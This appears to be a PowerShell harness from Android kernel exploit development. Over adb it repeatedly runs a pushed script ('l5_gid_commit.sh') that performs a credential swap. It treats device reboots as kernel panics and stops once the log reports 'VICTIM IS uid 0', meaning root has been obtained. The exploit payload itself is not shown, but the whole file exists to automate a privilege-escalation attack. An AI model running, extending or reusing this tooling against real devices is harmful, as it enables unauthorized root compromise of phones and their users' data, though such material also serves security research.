# Round 93/94 sweep: U -> cred swap -> S(commit).  Stops at the first run where
# the victim reports uid 0 with the process still alive.
param([int]$Attempts = 6)
$ErrorActionPreference = 'Continue'
$adb = 'adb'

function Wait-Boot {
    for ($i = 0; $i -lt 60; $i++) {
        $d = (& $adb devices 2>$null) -join ' '
        if ($d -match "`tdevice") {
            $b = (& $adb shell getprop sys.boot_completed 2>$null) -join ''
            if ($b -match '1') { Start-Sleep -Seconds 3; return $true }
        }
        Start-Sleep -Seconds 5
    }
    return $false
}

for ($n = 1; $n -le $Attempts; $n++) {
    if (-not (Wait-Boot)) { Write-Output "attempt ${n}: device never booted"; break }
    Write-Output "=== attempt $n ==="
    $null = & $adb shell "sh /data/local/tmp/l5_gid_commit.sh" 2>&1
    Start-Sleep -Seconds 2
    $alive = (& $adb shell "getprop sys.boot_completed" 2>$null) -join ''
    $log = (& $adb shell "cat /data/local/tmp/l5_r93.log 2>/dev/null" 2>$null) -join "`n"
    if (-not $alive -or -not $log -or $log.Length -lt 200) {
        Write-Output "  panic (rebooting)"
        continue
    }
    foreach ($pat in @('L5 unshare: [^\r\n]*', 'L5 gid commit: [^\r\n]*', 'child uid = \d+', 'VICTIM IS uid 0')) {
        $m = [regex]::Matches($log, $pat) | Select-Object -Last 1
        if ($m) { Write-Output ("  " + $m.Value) }
    }
    if ($log -match 'VICTIM IS uid 0') { Write-Output "  *** L5 REACHED ***"; break }
}
